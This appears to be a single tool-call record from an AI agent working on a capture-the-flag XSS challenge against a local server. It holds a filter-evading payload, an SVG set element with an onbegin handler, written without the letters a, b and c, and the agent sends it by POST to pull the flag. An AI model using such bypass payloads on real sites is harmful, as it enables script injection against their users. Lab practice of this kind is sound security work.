# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试完全不含a/b/c字符的SVG set+onbegin payload绕过过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证不含a/b/c字符的payload是否消除Sorry提示并返回flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"Sorry","method":"POST","post-params":"name=\u003csvg\u003e\u003cset onbegin=throw('XSS')\u003e","redirect-times":3,"regexp-match":"(?i)(flag|\\{[a-z0-9_-]+\\})","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"测试完全不含a/b/c字符的SVG set+onbegin payload绕过过滤","identifier":"xss_no_abc_svg_set_begin","next_movements":[{"id":"xss_no_a_payload_bypass","op":"done"}]}
```

